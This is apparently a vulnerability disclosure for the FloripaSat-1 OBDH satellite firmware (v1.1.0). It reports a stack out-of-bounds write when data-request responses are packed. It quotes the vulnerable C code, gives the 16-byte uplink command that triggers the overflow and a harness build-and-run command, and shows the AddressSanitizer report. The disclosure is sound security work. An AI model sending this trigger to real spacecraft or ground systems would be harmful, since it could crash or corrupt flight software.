### Overview

- Vendor : SpaceLab, Universidade Federal de Santa Catarina
- Product : FloripaSat-1 OBDH firmware
- Version : 1.1.0, commit e24bf3e
- Vulnerability Class : Out-of-bounds Write (CWE-787)

### Description

A vulnerability was identified in the data-request response path of the FloripaSat-1 OBDH firmware (version 1.1.0, Production). `send_requested_data()` passes `to_send_package[220]` to `get_packet()` for the first requested package. Because this call includes `WHOLE_ORBIT_DATA_FLAG`, `get_packet()` sets its local flags to `ALL_FLAGS` and packs every module, including the 204-byte `payload_brave` object, without checking the accumulated size. A DATA_REQUEST with a nonzero `packages_count` reaches this first-package path in normal operation; no WHOLE_ORBIT flag needs to be set in the request. The accumulated write reaches index 220 of `to_send_package`, and AddressSanitizer reports a one-byte stack out-of-bounds write in `pack_module_data()` at `store_data_task.c:165`.

### Vulnerability details

`obdh/firmware/src/communications_task.c:142-148` — command ID `0x21` reaches the data-request handler in normal operation:

```c
case FLORIPASAT_PACKET_UPLINK_DATA_REQUEST:
    debug_print_event_from_module(DEBUG_INFO, "Tasks", "New \"Data request\" telecommand received!");
    debug_new_line();

    if (operation_mode == NORMAL_OPERATION_MODE) {
        send_requested_data(received_telecommand);
    }
```

`obdh/firmware/src/communications_task.c:401-429` — the first package uses a 220-byte destination and a flag subset that still contains `WHOLE_ORBIT_DATA_FLAG`:

```c
request_data_packet_t rqt_packet;
uint32_t read_position;
uint16_t package_size = 0;
uint8_t to_send_package[220];
uint8_t pkt_pl[160];
...
rqt_packet = decode_request_data_telecommand(telecommand.data);

read_position = calculate_read_position(rqt_packet);

if (rqt_packet.packages_count-- > 0) {
    package_size = get_packet(to_send_package, ALL_FLAGS & (~PAYLOAD_BRAVE_FLAG), read_position++);
```

`WHOLE_ORBIT_DATA_FLAG` is bit `BITF` of `ALL_FLAGS`; removing only `PAYLOAD_BRAVE_FLAG` leaves it set.

`obdh/firmware/src/store_data_task.c:160-168` and `:185-205` — the packer writes by module size without checking `*total_package_size` against the remaining destination capacity:

```c
void pack_module_data(uint16_t flags, uint16_t bit_flag, uint8_t *module_data, uint8_t module_size, uint8_t* to_send_packet, uint16_t *total_package_size) {
    uint16_t i;

    if(has_flag(flags,bit_flag)) {
        for(i = 0; i < module_size; i++) {
            to_send_packet[*total_package_size + i] = module_data[i];
        }
        *total_package_size += module_size;
    }
}
```

```c
if(has_flag(WHOLE_ORBIT_DATA_FLAG, rqst_flags)) {
    flags = ALL_FLAGS;
}
...
pack_module_data(flags, PAYLOAD_RUSH_FLAG,  p_data_packet->payload_rush, sizeof(p_data_packet->payload_rush), to_send_packet, &package_size);
pack_module_data(flags, PAYLOAD_BRAVE_FLAG, (uint8_t *) &p_data_packet->payload_brave, sizeof(p_data_packet->payload_brave), to_send_packet, &package_size);
```

The preceding non-payload fields total 194 bytes in this build. The `payload_brave` copy then starts at offset 194 and writes through offset 397, crossing the 220-byte destination boundary at offset 220.

`obdh/firmware/include/floripasat_def.h:140-158` — the packed source structure contains the large payload object:

```c
typedef struct {
    uint16_t package_flags;
    uint8_t obdh_uptime             [4];
    uint8_t obdh_status             [6];
    uint8_t imu                     [12];
    uint8_t obdh_misc               [6];
    uint8_t solar_panels_sensors    [12];
    uint8_t main_radio              [19];
    uint8_t solar_panels            [18];
    uint8_t eps_misc                [8];
    uint8_t battery_monitor         [21];
    uint8_t temperatures            [21];
    uint8_t energy_level            [1];
    uint8_t payload_rush            [64];
    payload_brave_downlink_t payload_brave;
} data_packet_t;
```

### PoC

Place the attached `poc/` contents in a `harness_sequence/` directory beside `obdh/`, build the driver there, and run from the source-tree root.

The 16-byte command consists of the 8-byte command header followed by the request fields:

```text
21 50 55 34 35 47 4d 41  00 00 01 00 00 00 00 00
```

The request flags are `0x0000`, `packages_count` is `0x01`, and the remaining origin/offset fields are zero. Deliver the attached hex input as one decoded uplink command to the command dispatcher:

```bash
bash harness_sequence/build.sh
ASAN_OPTIONS=detect_leaks=0:halt_on_error=1 ./harness_sequence/harness_sequence_asan < harness_sequence/poc.hex
```

The input is accepted as command `0x21`, and the first package is requested because `packages_count=1`.

### Observation

AddressSanitizer reports the first out-of-bounds write at offset 220 of `to_send_package`:

```text
INPUT k=0 len=16 id=0x21
ERROR: AddressSanitizer: stack-buffer-overflow
WRITE of size 1
    #0 in pack_module_data ../obdh/firmware/src/store_data_task.c:165
    #1 in get_packet ../obdh/firmware/src/store_data_task.c:205
    #2 in send_requested_data ../obdh/firmware/src/communications_task.c:429
    #3 in communications_task ../obdh/firmware/src/communications_task.c:147
'to_send_package' (line 404) <== Memory access overflows this variable
SUMMARY: AddressSanitizer: stack-buffer-overflow ../obdh/firmware/src/store_data_task.c:165 in pack_module_data
```

The stack offsets belong to this build; the decisive facts are the write at `store_data_task.c:165`, the call through `get_packet():205` and `send_requested_data():429`, and the reported overflow of `to_send_package`.

The following captures show the actual replay and the diagnostic output described above.

![Stack buffer overflow during data-request response packing](image/data_request_pack_overflow/poc_20261221.png)

### References

- https://github.com/floripasat/obdh (FloripaSat-1 OBDH firmware, version 1.1.0)
